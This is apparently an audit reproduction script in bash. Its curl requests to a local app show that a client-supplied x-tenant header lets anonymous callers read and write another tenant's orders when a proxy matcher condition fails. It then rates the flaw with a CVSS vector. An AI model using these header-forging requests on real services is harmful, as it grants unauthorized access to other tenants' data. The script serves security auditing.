#!/usr/bin/env bash
# The escalation with no cookie and no duplicate: the matcher's `has` condition
# fails, so the Proxy never stamps identity, and the header the client sent is
# the one the data service believes.
#
# Usage: ./audit/repro/anonymous-escalation.sh [port]  (default 3210)
set -euo pipefail
PORT=${1:-3210}
OPS_PORT=$((PORT + 50))
KEY=${OPS_KEY:-inner-zone-9f2c}

ask() { curl -s "$@"; echo; }

curl -s -X POST -H "x-internal-key: $KEY" "http://127.0.0.1:$OPS_PORT/reset" >/dev/null

echo "# the matcher is a condition, so it is off for every request that misses it"
echo "-- no cookie, no header: the route has no identity to forward"
printf '   GET  /api/orders                                  -> '
ask "http://127.0.0.1:$PORT/api/orders"

echo "-- no cookie, one header: the client names the tenant"
printf '   GET  /api/orders   x-tenant: victim               -> '
ask -H 'x-tenant: victim' "http://127.0.0.1:$PORT/api/orders"

printf '   POST /api/orders   x-tenant: victim               -> '
ask -X POST -H 'x-tenant: victim' --data 'anonymous-row' "http://127.0.0.1:$PORT/api/orders"

echo
echo "# the victim, who sent no header and holds its own cookie"
printf '   GET  /api/orders   Cookie: tenant=acme; tenant=victim -> '
ask -H 'Cookie: tenant=acme; tenant=victim' "http://127.0.0.1:$PORT/api/orders"

echo
echo "# the data service is a second authority: it refuses a caller without its key"
printf '   GET  /orders       x-tenant: victim, no key       -> '
ask -H 'x-tenant: victim' "http://127.0.0.1:$OPS_PORT/orders"
printf '   GET  /orders       x-tenant: victim, with key     -> '
ask -H "x-internal-key: $KEY" -H 'x-tenant: victim' "http://127.0.0.1:$OPS_PORT/orders"

echo
node "$(dirname "$0")/cvss.mjs" 'AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:N'
